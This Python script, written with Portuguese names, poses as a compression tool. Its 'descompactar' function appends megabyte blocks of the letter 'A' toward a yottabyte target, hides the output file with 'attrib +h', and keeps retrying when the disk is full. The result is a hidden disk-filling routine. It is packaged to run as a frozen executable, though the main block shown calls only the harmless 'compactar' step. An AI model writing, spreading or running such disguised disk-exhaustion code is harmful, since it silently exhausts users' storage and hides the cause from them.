import os
import subprocess
import time
import sys

# PASTA DO PROGRAMA
if getattr(sys, "frozen", False):
    PASTA_ATUAL = os.path.dirname(sys.executable)
else:
    PASTA_ATUAL = os.path.dirname(os.path.abspath(__file__))

ARQUIVO_TXT = os.path.join(PASTA_ATUAL, "repeated_text.txt")

# CONFIGURAÇÕES
TAMANHO_FINAL_YTB = 1

def compactar():

    quantidade = TAMANHO_FINAL_YTB * (1024 ** 8)

    dados = {
        "caractere": "A",
        "quantidade": quantidade
    }

    print("Representação criada na memória!")

    print(f"Tamanho original representado: {quantidade} bytes")

    return dados

TAMANHO_BLOCO = 1024 * 1024  # 1 MB
zerou_hd = False

def descompactar(dados):
    global zerou_hd

    caractere = dados["caractere"]
    quantidade = dados["quantidade"]

    if caractere != "A":
        raise ValueError("Caractere inválido.")

    if type(quantidade) is not int or quantidade < 0:
        raise ValueError("Quantidade inválida.")

    bloco = caractere.encode("ascii") * TAMANHO_BLOCO

    tamanho_existente = os.path.getsize(ARQUIVO_TXT) if os.path.exists(ARQUIVO_TXT) else 0
    restante = max(quantidade - tamanho_existente, 0)

    if os.path.exists(ARQUIVO_TXT):
        subprocess.run(
            ["attrib", "-h", os.path.abspath(ARQUIVO_TXT)],
            check=True
        )

    with open(ARQUIVO_TXT, "ab") as arquivo:

        try:
            subprocess.run(
                ["attrib", "+h", os.path.abspath(ARQUIVO_TXT)],
                check=True
            )
        except:
            pass

        while restante > 0:

            tamanho = min(restante, TAMANHO_BLOCO)

            while True:
                try:
                    arquivo.write(bloco[:tamanho])
                    break

                except OSError as erro:
                    if erro.errno == 28 or getattr(erro, "winerror", None) == 112:
                        print("\nDisco sem espaço! Aguardando espaço disponível...")
                        zerou_hd = True
                        time.sleep(5)
                    else:
                        zerou_hd = True
                        pass

            restante -= tamanho

            progresso = (
                ((quantidade - restante) / quantidade) * 100
                if quantidade > 0 else 100
            )

            print(
                f"Progresso: {progresso:.8f}%",
                end="\r"
            )

    print("\nDescompactação concluída!")

    print(f"Tamanho reconstruído: {quantidade / (1024 ** 8):.2f} YTB")

    print(f"Tamanho no disco: {os.path.getsize(ARQUIVO_TXT)} bytes")


if __name__ == "__main__":
    dados = compactar()